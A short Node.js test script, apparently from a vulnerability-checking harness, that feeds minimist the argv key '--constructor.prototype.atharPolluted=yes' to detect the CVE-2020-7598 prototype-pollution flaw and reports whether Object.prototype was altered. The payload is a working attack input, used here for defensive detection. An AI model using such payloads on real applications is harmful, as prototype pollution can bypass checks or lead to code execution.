// CVE-2020-7598 payload: a dotted key that walks constructor -> prototype -> property.
// Triggered = Object.prototype gained a property from attacker-controlled argv.
const path = require("path");
const root = process.env.ATHAR_TARGET;
// ATHAR_ENTRY lets the variant engine point the same payload at a candidate module.
const entry = process.env.ATHAR_ENTRY || null;
void entry;
const minimist = require(path.resolve(root, process.env.ATHAR_ENTRY || "index.js"));

delete Object.prototype.atharPolluted;
minimist(["--constructor.prototype.atharPolluted=yes"]);
const triggered = {}.atharPolluted === "yes";
delete Object.prototype.atharPolluted;

process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered
    ? "argv key constructor.prototype reached Object.prototype"
    : "argv key constructor.prototype was rejected",
}) + "\n");
